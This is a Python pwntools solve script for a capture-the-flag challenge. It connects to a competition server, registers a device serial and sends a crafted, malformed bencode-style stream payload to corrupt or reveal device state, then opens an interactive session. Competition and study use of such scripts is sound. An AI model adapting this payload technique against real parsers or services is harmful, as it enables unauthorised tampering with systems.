#!/usr/bin/env python3
from pwn import *

HOST = "tcp.sasc.tf"
PORT = 6767

context.log_level = "info"

SN = b"SHCTDDJ0000001"


def drain(io, timeout=0.5):
    """Read whatever the server currently has available."""
    data = b""

    while True:
        try:
            chunk = io.recv(timeout=timeout)
        except EOFError:
            break

        if not chunk:
            break

        data += chunk

        # After receiving something, use a short timeout to
        # collect the remainder without blocking indefinitely.
        timeout = 0.15

    if data:
        print(data.decode(errors="replace"), end="")

    return data


def send_menu(io, choice):
    drain(io)
    log.info(f"MENU -> {choice}")
    io.sendline(str(choice).encode())
    sleep(0.2)
    drain(io)


def add_device(io):
    send_menu(io, 3)

    log.info(f"SERIAL -> {SN!r}")
    io.sendline(SN)

    sleep(0.3)
    drain(io)


def send_stream(io, payload):
    send_menu(io, 6)

    log.info(f"STREAM -> {payload!r}")
    io.sendline(payload)

    sleep(0.5)
    drain(io)


def main():
    io = remote(HOST, PORT)

    # Give the banner/menu time to arrive.
    sleep(0.5)
    drain(io)

    # ---------------------------------------------------------
    # Add TDDJ
    # ---------------------------------------------------------

    add_device(io)

    # ---------------------------------------------------------
    # Option 6
    #
    # IMPORTANT:
    # Don't wait for another ">> " here.
    # send_menu() already drains the menu.
    # ---------------------------------------------------------

    payload = (
        b"14:"
        + SN
        + b"d"
        + b"3:dat"
        + b"lf1.0qq"
        + b"q"
    )

    send_stream(io, payload)

    # ---------------------------------------------------------
    # Show state
    # ---------------------------------------------------------

    send_menu(io, 2)

    log.info(f"SERIAL -> {SN!r}")
    io.sendline(SN)

    sleep(0.5)
    drain(io)

    io.interactive()


if __name__ == "__main__":
    main()
